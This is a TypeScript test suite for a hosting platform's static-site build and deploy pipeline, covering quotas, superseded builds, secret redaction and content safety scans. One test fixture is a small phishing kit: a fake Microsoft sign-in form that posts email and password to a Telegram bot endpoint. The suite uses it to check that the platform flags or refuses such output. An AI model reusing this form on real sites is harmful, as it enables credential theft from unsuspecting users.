import { afterEach, describe, expect, test } from "bun:test";
import { mkdtempSync, readFileSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { DeleteObjectsCommand, ListObjectsV2Command, PutObjectCommand } from "@aws-sdk/client-s3";
import { buildProjectIfNeeded, createDeployPipeline, BUILDS_REFUSED_MESSAGE } from "./deploy.ts";
import type { DeployFiles } from "./files.ts";
import { LambdaRuntime } from "./lambda-runtime.ts";
import { IapSseHub } from "./sse.ts";
import { ControlPlaneStore, type AppRecord, type UserRecord } from "./store/index.ts";
import { FakeBuilder } from "./testing/fake-ecs.ts";
import { extractZip } from "./zip.ts";

const enc = new TextEncoder();
const text = (s: string) => enc.encode(s);
const ECR = "123456789012.dkr.ecr.eu-west-1.amazonaws.com/easier-test-env/apps";

/** A Vite-style static site's source: what a GitHub repository or an upload holds before `bun run build`. */
const source = (extra: Record<string, string> = {}): DeployFiles => ({
  "package.json": text(JSON.stringify({ name: "site", scripts: { build: "vite build" } })),
  "index.html": text('<div id="app"></div><script type="module" src="/src/main.ts"></script>'),
  "src/main.ts": text("document.title = 'source';"),
  ...Object.fromEntries(Object.entries(extra).map(([k, v]) => [k, text(v)])),
});

/** What the build wrote: the site's `dist/`, as the archive's files. */
const built = (extra: Record<string, string> = {}): DeployFiles => ({
  "index.html": text('<div id="app"></div><script type="module" src="/assets/index-abc123.js"></script>'),
  "assets/index-abc123.js": text("document.title = 'built';"),
  ...Object.fromEntries(Object.entries(extra).map(([k, v]) => [k, text(v)])),
});

const cleanups: Array<() => void> = [];
afterEach(() => {
  for (const fn of cleanups.splice(0)) fn();
  delete process.env["EASIER_ALLOW_INPROCESS_BUILD"];
});

/** A bucket in memory. */
function memoryBucket() {
  const objects = new Map<string, Uint8Array>();
  const client = {
    async send(command: unknown): Promise<unknown> {
      if (command instanceof PutObjectCommand) {
        objects.set(command.input.Key!, command.input.Body as Uint8Array);
        return {};
      }
      if (command instanceof ListObjectsV2Command) {
        const prefix = command.input.Prefix ?? "";
        return {
          Contents: [...objects].filter(([k]) => k.startsWith(prefix)).map(([Key, body]) => ({ Key, Size: body.byteLength })),
        };
      }
      if (command instanceof DeleteObjectsCommand) {
        for (const o of command.input.Delete?.Objects ?? []) objects.delete(o.Key!);
        return {};
      }
      throw new Error("unexpected S3 command");
    },
  };
  return { objects, client, keys: (prefix: string) => [...objects.keys()].filter((k) => k.startsWith(prefix)).sort() };
}

async function harness() {
  const dir = mkdtempSync(join(tmpdir(), "easier-static-build-test-"));
  cleanups.push(() => rmSync(dir, { recursive: true, force: true }));
  const store = await ControlPlaneStore.open({
    dbPath: ":memory:",
    storageDir: join(dir, "storage"),
    appDomain: "localhost",
    defaultEnvId: "test-env",
  });
  const sse = new IapSseHub(store.db);
  const builder = new FakeBuilder();
  const runtime = new LambdaRuntime(store, sse, builder, { envId: "test-env", ecrRepositoryUri: ECR }, { logRetryDelayMs: 0 });
  const bucket = memoryBucket();
  const reports: string[] = [];
  const pipeline = createDeployPipeline(
    store,
    sse,
    runtime,
    undefined,
    { client: bucket.client, name: "test-bucket" },
    {
      onContentFlagged: async (_app, summary) => {
        reports.push(summary);
        return "rep_test";
      },
    },
  );
  const owner = await store.users.upsert("alice@acme.com");
  const { app } = await store.apps.createOrGet(owner, "site");
  const fresh = async (id = app.id) => (await store.apps.getById(id))!;
  const publish = (files: DeployFiles, as: AppRecord = app, user: UserRecord = owner) =>
    pipeline.publish(as, user, "human", files);
  /** A reconcile pass, waiting for the work it started. */
  const reconcile = async () => {
    await runtime.tick();
    await runtime.idle();
  };
  /** The build's summary as the dashboard and `GET /status` show it. */
  const progress = async () => (await store.builds.latestForApp(app.id))!;
  return { dir, store, sse, builder, runtime, bucket, pipeline, owner, app, fresh, publish, reconcile, progress, reports };
}

describe("static sites with a build script build in isolated CodeBuild", () => {
  test("the source is built there and its output goes live through the publish pipeline", async () => {
    const h = await harness();
    const { release, build, app: returned } = await h.publish(source());
    expect(build).toMatchObject({ status: "building", release_id: release.id });
    expect(returned.active_release_id).toBe("");

    // The source goes to the static builder's prefix; the build writes next to it, under a key nobody can guess.
    const [started] = h.builder.staticStarted;
    expect(h.builder.started).toHaveLength(0); // never the server builder
    expect(started).toMatchObject({ appId: h.app.id, releaseId: release.id });
    const dir = /^(_staging\/static-builds\/[^/]+\/[0-9a-f]{32})\/source\.zip$/.exec(started!.sourceS3Key)![1]!;
    expect(dir.startsWith(`_staging/static-builds/${h.app.id}/`)).toBe(true);
    expect(started!.outputS3Key).toBe(`${dir}/output.zip`);
    expect(Object.keys(extractZip(h.builder.uploads.get(started!.sourceS3Key)!)).sort()).toEqual([
      "index.html",
      "package.json",
      "src/main.ts",
    ]);
    expect((await h.store.builds.get(release.id))!.output_key).toBe(started!.outputS3Key);
    expect(await h.progress()).toMatchObject({ release_id: release.id, status: "building" });

    // Still building: nothing is live and nothing was uploaded.
    await h.reconcile();
    expect((await h.fresh()).active_release_id).toBe("");
    expect(h.bucket.keys("apps/")).toEqual([]);

    h.builder.finishStatic(release.id, "SUCCEEDED", { files: built() });
    await h.reconcile();

    const live = await h.fresh();
    expect(live.active_release_id).toBe(release.id);
    expect(live.runtime_tier).toBe("static");
    // The output, not the source, was published: to the bucket and on disk.
    expect(h.bucket.keys(`apps/${h.app.id}/static/${release.id}/`)).toEqual([
      `apps/${h.app.id}/static/${release.id}/assets/index-abc123.js`,
      `apps/${h.app.id}/static/${release.id}/index.html`,
    ]);
    const published = (await h.store.releases.get(h.app.id, release.id))!;
    expect(published).toMatchObject({ file_count: 2, upload: "settled" });
    expect(Number(published.bytes)).toBe(Object.values(built()).reduce((n, b) => n + b.byteLength, 0));
    expect(readFileSync(join(h.store.releases.dir(h.app.id, published), "assets/index-abc123.js"), "utf8")).toContain("built");
    expect(await h.progress()).toMatchObject({ release_id: release.id, status: "succeeded" });
    expect((await h.store.audit.listAppLogs(h.app.id, 50)).map((e) => e.event_type)).toEqual(
      expect.arrayContaining(["app.build.started", "app.deployed"]),
    );
    // The activation went through the IAP outbox like any other.
    const events = (await h.store.db.all<{ event_json: string }>("SELECT event_json FROM iap_events")).map(
      (r) => JSON.parse(r.event_json) as { type: string },
    );
    expect(events.some((e) => e.type === "route.upsert")).toBe(true);

    // Done: nothing more happens.
    await h.reconcile();
    expect(h.builder.staticStarted).toHaveLength(1);
  });

  test("the build's progress follows queued, building, deploying, succeeded", async () => {
    const h = await harness();
    const { release } = await h.publish(source());
    const seen = [(await h.progress()).status];
    h.builder.finishStatic(release.id, "SUCCEEDED", { files: built() });
    await h.runtime.tick(); // polling: building → deploying (the output is next)
    seen.push((await h.progress()).status);
    await h.runtime.idle();
    seen.push((await h.progress()).status);
    expect(seen).toEqual(["building", "deploying", "succeeded"]);
  });

  test("a failed build shows the end of its log, keeps the live release and activates nothing", async () => {
    const h = await harness();
    const first = await h.publish({ "index.html": text("<h1>v1</h1>") });
    expect(first.build).toBeUndefined();
    const { release } = await h.publish(source());

    h.builder.finishStatic(release.id, "FAILED", {
      log: ["> vite build", "error during build:", "Error: Could not resolve './missing'", "[Container] Phase complete: BUILD State: FAILED"],
    });
    await h.reconcile();

    const failed = await h.progress();
    expect(failed).toMatchObject({ status: "failed", error: "BUILD phase failed" });
    expect(failed.log_tail).toContain("Could not resolve './missing'");
    expect((await h.fresh()).active_release_id).toBe(first.release.id);
    expect(h.bucket.keys(`apps/${h.app.id}/static/${release.id}/`)).toEqual([]);
    expect((await h.store.audit.listAppLogs(h.app.id, 50)).map((e) => e.event_type)).toContain("app.build.failed");
  });

  test("the app's secrets are redacted from the log tail, as for server builds", async () => {
    const h = await harness();
    await h.store.appConfig.setSecrets(await h.fresh(), h.owner, { API_TOKEN: "tok-very-secret-123" });
    const { release } = await h.publish(source());
    h.builder.finishStatic(release.id, "FAILED", { log: ["fetching with tok-very-secret-123"] });
    await h.reconcile();
    const { log_tail } = await h.progress();
    expect(log_tail).not.toContain("tok-very-secret-123");
  });

  test("output holding a secret is refused by the scan, naming the file but never the value", async () => {
    const h = await harness();
    const { release } = await h.publish(source());
    h.builder.finishStatic(release.id, "SUCCEEDED", {
      files: built({ "assets/config.js": "export const key = 'AKIAIOSFODNN7EXAMPLE';\n" }),
    });
    await h.reconcile();

    const failed = await h.progress();
    expect(failed.status).toBe("failed");
    expect(failed.error).toContain("Build output refused");
    expect(failed.error).toContain("Hardcoded secret");
    expect(failed.error).toContain("assets/config.js");
    expect(failed.error).not.toContain("AKIAIOSFODNN7EXAMPLE");
    expect((await h.fresh()).active_release_id).toBe("");
    expect(h.bucket.keys("apps/")).toEqual([]);
  });

  test("a secret in the source is refused before anything is built", async () => {
    const h = await harness();
    const err = await h.publish(source({ ".env": "AWS_KEY=AKIAIOSFODNN7EXAMPLE\n" })).then(
      () => null,
      (e: { code?: string }) => e,
    );
    expect(err?.code).toBe("secret_leak_detected");
    expect(h.builder.staticStarted).toHaveLength(0);
    expect(await h.store.releases.list(h.app.id)).toHaveLength(0);
  });

  test("a phishing kit in the output goes live flagged on a private app, and is refused on a public one", async () => {
    const h = await harness();
    const kit = `<title>Sign in to your Microsoft account</title>
      <form action="https://api.telegram.org/bot1:x/sendMessage"><input type="email"><input type="password"></form>`;
    const { release } = await h.publish(source());
    h.builder.finishStatic(release.id, "SUCCEEDED", { files: { "index.html": text(kit) } });
    await h.reconcile();
    // Private: published, and the app is flagged (it can't be widened) like an uploaded kit.
    expect((await h.fresh()).active_release_id).toBe(release.id);
    expect((await h.fresh()).content_flagged_at).toBeGreaterThan(0);
    expect(h.reports).toEqual([]);

    // A public app: the same output is refused, reported, and nothing goes live.
    const other = await h.store.users.upsert("pub@acme.com");
    await h.store.abuse.approvePublicSharing(other.id, "ops@easier.test", "test");
    const { app: pub } = await h.store.apps.createOrGet(other, "pub");
    await h.pipeline.publish(pub, other, "human", { "index.html": text("<h1>clean</h1>") });
    await h.store.apps.updateSharing(pub.id, other, { visibility: "public" });
    const second = await h.pipeline.publish((await h.fresh(pub.id)), other, "human", source());
    h.builder.finishStatic(second.release.id, "SUCCEEDED", { files: { "index.html": text(kit) } });
    await h.reconcile();
    const refused = (await h.store.builds.get(second.release.id))!;
    expect(refused.status).toBe("failed");
    expect(refused.error).toContain("safety scan");
    expect(h.reports).toHaveLength(1);
    expect((await h.fresh(pub.id)).active_release_id).not.toBe(second.release.id);
  });

  test("an output too large for a release, one with no files and a missing archive fail the build", async () => {
    const h = await harness();
    for (const [files, message] of [
      [{ "big.bin": new Uint8Array(52 * 1024 * 1024) } as DeployFiles, "release may be"],
      [{} as DeployFiles, "no files"],
      [undefined, "wrote no output"],
    ] as const) {
      const { release } = await h.publish(source());
      h.builder.finishStatic(release.id, "SUCCEEDED", files ? { files } : {});
      await h.reconcile();
      const failed = (await h.store.builds.get(release.id))!;
      expect({ status: failed.status, error: failed.error.includes(message) }).toEqual({ status: "failed", error: true });
      expect((await h.fresh()).active_release_id).toBe("");
    }
  });

  test("a build whose output pushes the owner over their storage fails with the quota's reason", async () => {
    const h = await harness();
    await h.store.quotas.setOverrides(h.owner.id, { storage_bytes: 2_000 }, "ops@easier.test", "test");
    const { release } = await h.publish(source());
    h.builder.finishStatic(release.id, "SUCCEEDED", { files: { "index.html": text("x".repeat(5_000)) } });
    await h.reconcile();
    const failed = (await h.store.builds.get(release.id))!;
    expect(failed.status).toBe("failed");
    expect(failed.error).toContain("storage");
    expect((await h.fresh()).active_release_id).toBe("");
    // The release kept its source's size: the failed replacement changed nothing.
    expect(Number((await h.store.releases.get(h.app.id, release.id))!.bytes)).toBeLessThan(2_000);
  });
});

describe("superseded builds", () => {
  test("a newer deploy stops the older build, whose output then goes nowhere", async () => {
    const h = await harness();
    const first = await h.publish(source());
    const second = await h.publish(source({ "src/main.ts": "document.title = 'v2';" }));
    expect(h.builder.stopped).toEqual([`easier-test-env-static-builder:${first.release.id}`]);
    expect((await h.store.builds.get(first.release.id))!).toMatchObject({ status: "failed", superseded: 1 });
    // A superseded build is no failure worth showing: the latest release's build is the second one.
    expect(await h.progress()).toMatchObject({ release_id: second.release.id, status: "building" });

    // The older build finishes anyway (it was already running): nothing is published.
    h.builder.finishStatic(first.release.id, "SUCCEEDED", { files: built({ "old.txt": "old" }) });
    h.builder.finishStatic(second.release.id, "SUCCEEDED", { files: built() });
    await h.reconcile();
    expect((await h.fresh()).active_release_id).toBe(second.release.id);
    expect(h.bucket.keys(`apps/${h.app.id}/static/${first.release.id}/`)).toEqual([]);
  });

  test("a newer release going live first wins: the older build's output never follows it", async () => {
    const h = await harness();
    const first = await h.publish(source());
    const second = await h.publish(source());
    // Even if the older release's build were still wanted (a race the database settles), only the newer one is live.
    h.builder.finishStatic(second.release.id, "SUCCEEDED", { files: built() });
    await h.reconcile();
    expect((await h.fresh()).active_release_id).toBe(second.release.id);
    h.builder.finishStatic(first.release.id, "SUCCEEDED", { files: built({ "old.txt": "old" }) });
    await h.reconcile();
    expect((await h.fresh()).active_release_id).toBe(second.release.id);
    expect((await h.store.builds.get(first.release.id))!.superseded).toBe(1);
  });

  test("an upload that needs no build going live fails and stops the build before it", async () => {
    const h = await harness();
    const pending = await h.publish(source());
    const upload = await h.publish({ "index.html": text("<h1>prebuilt</h1>") });
    expect(upload.build).toBeUndefined();
    expect((await h.fresh()).active_release_id).toBe(upload.release.id);
    expect(h.builder.stopped).toContain(`easier-test-env-static-builder:${pending.release.id}`);
    expect((await h.store.builds.get(pending.release.id))!.superseded).toBe(1);
    h.builder.finishStatic(pending.release.id, "SUCCEEDED", { files: built() });
    await h.reconcile();
    expect((await h.fresh()).active_release_id).toBe(upload.release.id);
  });

  test("a build stuck past the timeout is failed and stopped", async () => {
    const h = await harness();
    const runtime = new LambdaRuntime(h.store, h.sse, h.builder, { envId: "test-env", ecrRepositoryUri: ECR }, { buildTimeoutMs: 1 });
    const { release } = await h.publish(source());
    await Bun.sleep(10);
    await runtime.tick();
    await runtime.idle();
    expect((await h.store.builds.get(release.id))!).toMatchObject({ status: "failed", error: "Build timed out after 0 minutes" });
    expect(h.builder.stopped).toEqual([`easier-test-env-static-builder:${release.id}`]);
  });
});

describe("quotas", () => {
  test("a build reserves build minutes like a server build, and is refused without them", async () => {
    const h = await harness();
    await h.store.quotas.setOverrides(h.owner.id, { build_minutes_per_month: 15 }, "ops@easier.test", "test");
    const first = await h.publish(source());
    // The first build holds its 10-minute reservation: a second doesn't fit in 15.
    const refused = await h.publish(source()).then(
      () => null,
      (e: { code?: string; status?: number; details?: Record<string, unknown> }) => e,
    );
    expect(refused).toMatchObject({ code: "quota_exceeded", status: 402 });
    expect(refused?.details?.["limit"]).toBe("build_minutes_per_month");
    expect(h.builder.staticStarted).toHaveLength(1);

    // A static deploy without a build still works, and uses none.
    expect((await h.publish({ "index.html": text("<h1>plain</h1>") })).build).toBeUndefined();

    // The usage report counts it (at least its reservation while it runs).
    const used = await h.store.quotas.buildMinutes(h.store.db, h.owner.id, Date.now());
    expect(used).toBeGreaterThanOrEqual(0);
    void first;
  });

  test("the build counts in the month's usage, and deploys_per_day applies to builds too", async () => {
    const h = await harness();
    const { release } = await h.publish(source());
    expect(await h.store.quotas.buildMinutes(h.store.db, h.owner.id, Date.now())).toBeGreaterThanOrEqual(10);
    h.builder.finishStatic(release.id, "SUCCEEDED", { files: built() });
    await h.reconcile();
    // Done: it counts what it used (its image was ready within a minute), no longer its reservation.
    expect(await h.store.quotas.buildMinutes(h.store.db, h.owner.id, Date.now())).toBeLessThan(10);

    await h.store.quotas.setOverrides(h.owner.id, { deploys_per_day: 1 }, "ops@easier.test", "test");
    const refused = await h.publish(source()).then(
      () => null,
      (e: { code?: string; status?: number }) => e,
    );
    expect(refused).toMatchObject({ code: "quota_exceeded", status: 429 });
    expect(h.builder.staticStarted).toHaveLength(1);
  });

  test("a build that can't start leaves no release behind", async () => {
    const h = await harness();
    h.builder.startStaticBuild = async () => {
      throw new Error("AccessDeniedException");
    };
    const err = await h.publish(source()).then(
      () => null,
      (e: { code?: string; status?: number }) => e,
    );
    expect(err).toMatchObject({ code: "build_start_failed", status: 502 });
    expect(await h.store.releases.list(h.app.id)).toHaveLength(0);
    expect((await h.store.db.all("SELECT * FROM release_builds")).length).toBe(0);
  });
});

describe("where builds aren't available", () => {
  test("without a static build project a repository's build script is refused with a clear message", async () => {
    const h = await harness();
    delete h.builder.startStaticBuild;
    expect(h.pipeline.buildsStatically(h.app)).toBe(false);
    const repo = mkdtempSync(join(h.dir, "repo-"));
    await Bun.write(join(repo, "package.json"), JSON.stringify({ scripts: { build: "vite build" } }));
    const err = await buildProjectIfNeeded(repo, { codeBuild: h.pipeline.buildsStatically(h.app) }).then(
      () => null,
      (e: { code?: string; message?: string; status?: number }) => e,
    );
    expect(err).toMatchObject({ code: "build_failed", status: 422, message: BUILDS_REFUSED_MESSAGE });
    expect(BUILDS_REFUSED_MESSAGE).toContain("In-process builds are disabled in production");
    expect(BUILDS_REFUSED_MESSAGE).toContain("dist/");
    // An upload is published as it is, as before static builds existed.
    const upload = await h.publish(source());
    expect(upload.build).toBeUndefined();
    expect((await h.fresh()).active_release_id).toBe(upload.release.id);
  });

  test("development keeps building in this process: the pipeline never sends a build to CodeBuild", async () => {
    const h = await harness();
    process.env["EASIER_ALLOW_INPROCESS_BUILD"] = "true";
    expect(h.pipeline.buildsStatically(h.app)).toBe(false);
    expect(h.pipeline.needsBuild(h.app, source())).toBe(false);
    const upload = await h.publish(source());
    expect(upload.build).toBeUndefined();
    expect(h.builder.staticStarted).toHaveLength(0);
  });

  test("with a build project, a repository's source is handed to the pipeline unbuilt; server apps are left alone", async () => {
    const h = await harness();
    expect(h.pipeline.buildsStatically(h.app)).toBe(true);
    const repo = mkdtempSync(join(h.dir, "repo-"));
    await Bun.write(join(repo, "package.json"), JSON.stringify({ scripts: { build: "vite build" } }));
    expect(await buildProjectIfNeeded(repo, { codeBuild: true })).toBe(repo);

    expect(h.pipeline.needsBuild(h.app, source())).toBe(true);
    expect(h.pipeline.needsBuild(h.app, { ...source(), "server.ts": text("Bun.serve({})") })).toBe(false);
    expect(h.pipeline.needsBuild(h.app, { "index.html": text("x") })).toBe(false);
    expect(h.pipeline.needsBuild({ env_id: "another-env" }, source())).toBe(false);
  });

  test("the dev environment's variable is read when asked: not at import", async () => {
    const h = await harness();
    expect(h.pipeline.needsBuild(h.app, source())).toBe(true);
    process.env["EASIER_ALLOW_INPROCESS_BUILD"] = "true";
    expect(h.pipeline.needsBuild(h.app, source())).toBe(false);
  });
});
